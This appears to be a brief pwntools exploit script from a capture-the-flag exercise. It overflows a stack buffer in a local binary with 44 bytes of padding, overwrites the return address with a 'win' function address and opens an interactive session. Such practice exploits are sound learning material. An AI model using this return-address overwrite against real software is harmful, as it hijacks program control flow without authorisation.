from pwn import *
p = process('./pwn')
offset = 44
win = 0x08048586
payload = b'a' * 44 + p32(win)
p.sendline(payload)
p.interactive()
